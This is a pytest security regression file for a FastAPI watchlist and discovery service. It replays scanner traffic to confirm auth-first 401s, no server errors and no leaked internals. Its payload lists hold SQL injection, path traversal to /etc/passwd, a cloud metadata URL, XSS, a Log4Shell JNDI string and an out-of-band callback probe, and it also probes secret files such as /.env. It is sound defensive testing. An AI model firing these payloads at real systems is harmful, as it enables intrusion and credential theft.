"""Replay the automated-scanner traffic seen in the HF Space uvicorn log.

The scanner pulled /openapi.json, then fuzzed every parameter of every endpoint it
found with SQL-injection characters, path traversal and a callback URL. For each
endpoint x param x payload we assert:

* unauthenticated (no token, or a bad token) -> 401, and never a 422 that would
  describe the parameter schema;
* authenticated -> never 5xx, and the body never carries internal details.
"""

from __future__ import annotations

from urllib.parse import quote

import pytest

from .conftest import AUTH, BAD_AUTH

PAYLOADS = [
    "'",
    ";",
    "' OR '1'='1",
    "1;DROP TABLE user_watchlist--",
    "1' AND SLEEP(5)--",
    "../../../../etc/passwd",
    "..%2F..%2F..%2Fetc%2Fpasswd",
    "\\WINDOWS\\win.ini",
    "..\\..\\..\\..\\WINDOWS\\win.ini",
    "https://app.7f3k2q9x.com",  # out-of-band callback probe
    "http://169.254.169.254/latest/meta-data/",
    "%00",
    "-1",
    "99999999999999999999999",
    "<script>alert(1)</script>",
    "${jndi:ldap://x.invalid/a}",
    "A" * 5000,
]

# Endpoints and query params the scanner hit (ca_year_filter is not a real param;
# the scanner guessed it, and unknown params must be harmless too).
SCANNED = {
    "/v2/users/me/watchlist": [
        "page", "page_size", "q", "status", "year_min", "year_max", "sort", "ca_year_filter",
    ],
    "/v2/users/me/watchlist/exists": ["media_id", "media_type"],
    "/v2/users/me/taste_profile": ["media_type"],
    "/discovery/for-you/why": ["query_id", "batch"],
    "/discovery/explore/why": ["query_id", "batch"],
}

CASES = [
    (path, param, payload)
    for path, params in SCANNED.items()
    for param in params
    for payload in PAYLOADS
]

LEAK_MARKERS = (
    "Traceback",
    'File "',
    "Exception",
    "invalid JWT",
    "supabase.invalid",
    "postgrest",
    "pydantic",
    "/workspace/",
    "site-packages",
)


def _assert_no_leak(resp):
    body = resp.text
    for marker in LEAK_MARKERS:
        assert marker not in body, f"{resp.request.url} leaked {marker!r}: {body[:300]}"


def _ids(case):
    path, param, payload = case
    return f"{path}?{param}={payload[:24]!r}"


@pytest.mark.parametrize("case", CASES, ids=[_ids(c) for c in CASES])
@pytest.mark.parametrize("headers", [{}, BAD_AUTH], ids=["no-token", "bad-token"])
def test_unauthenticated_query_payloads_get_401(client, case, headers):
    path, param, payload = case
    resp = client.get(path, params={param: payload}, headers=headers)
    assert resp.status_code == 401, (resp.status_code, resp.text[:300])
    assert resp.json() == {"detail": "Not authenticated"}
    _assert_no_leak(resp)


@pytest.mark.parametrize("case", CASES, ids=[_ids(c) for c in CASES])
def test_authenticated_query_payloads_never_5xx(client, case):
    path, param, payload = case
    resp = client.get(path, params={param: payload}, headers=AUTH)
    assert 200 <= resp.status_code < 500, (resp.status_code, resp.text[:300])
    assert resp.status_code != 401
    _assert_no_leak(resp)


@pytest.mark.parametrize("payload", PAYLOADS, ids=[p[:24] for p in PAYLOADS])
def test_watchlist_item_path_payloads(client, payload):
    path = "/v2/users/me/watchlist/" + quote(payload, safe="")
    unauth = client.get(path)
    # A payload containing "/" no longer matches the {id} route at all -> 404
    # before auth; everything else must be 401.
    expected_unauth = {401, 404} if "/" in payload or "%2F" in payload else {401}
    assert unauth.status_code in expected_unauth, (unauth.status_code, unauth.text[:200])
    _assert_no_leak(unauth)

    authed = client.get(path, headers=AUTH)
    assert 400 <= authed.status_code < 500, (authed.status_code, authed.text[:200])
    _assert_no_leak(authed)


POST_ENDPOINTS = [
    "/discovery/explore",
    "/discovery/explore/rerun",
    "/discovery/for-you",
    "/discovery/telemetry/final_recs",
    "/v2/users/me/watchlist",
    "/v2/users/me/watchlist/keys/lookup",
    "/v2/interactions",
]

BODIES = [
    "{not json",  # parsed by FastAPI *before* auth deps run
    '{"query_id": "\' OR 1=1--", "session_id": "../../etc/passwd"}',
    '{"media_id": "https://app.7f3k2q9x.com", "media_type": ";"}',
    "[]",
]


@pytest.mark.parametrize("path", POST_ENDPOINTS)
@pytest.mark.parametrize("body", BODIES, ids=["malformed", "sqli", "url", "array"])
@pytest.mark.parametrize("headers", [{}, BAD_AUTH], ids=["no-token", "bad-token"])
def test_unauthenticated_bodies_get_401_not_422(client, path, body, headers):
    resp = client.post(
        path, content=body, headers={"Content-Type": "application/json", **headers}
    )
    assert resp.status_code == 401, (resp.status_code, resp.text[:300])
    _assert_no_leak(resp)


@pytest.mark.parametrize("path", POST_ENDPOINTS)
@pytest.mark.parametrize("body", BODIES, ids=["malformed", "sqli", "url", "array"])
def test_authenticated_bad_bodies_get_generic_422(client, path, body):
    resp = client.post(
        path, content=body, headers={"Content-Type": "application/json", **AUTH}
    )
    assert resp.status_code == 422, (resp.status_code, resp.text[:300])
    # With docs off, no field names / schema in the error.
    assert resp.json() == {"detail": "Invalid request"}


def test_validation_detail_shown_when_docs_enabled(make_app):
    from fastapi.testclient import TestClient

    from app.security import SecurityConfig

    app = make_app(SecurityConfig(enable_docs=True, rate_limit_enabled=False))
    resp = TestClient(app).get(
        "/v2/users/me/watchlist", params={"page_size": "1000"}, headers=AUTH
    )
    assert resp.status_code == 422
    assert resp.json()["detail"][0]["loc"] == ["query", "page_size"]


@pytest.mark.parametrize(
    "path",
    ["/.git/config", "/.env", "/.claude/settings.json", "/v1/models", "/api/tags",
     "/chat/completions", "/api/generate", "/mcp", "/sse", "/actuator",
     "/swagger-ui.html", "/swagger.json"],
)
def test_recon_paths_404(client, path):
    resp = client.get(path)
    assert resp.status_code == 404
    _assert_no_leak(resp)
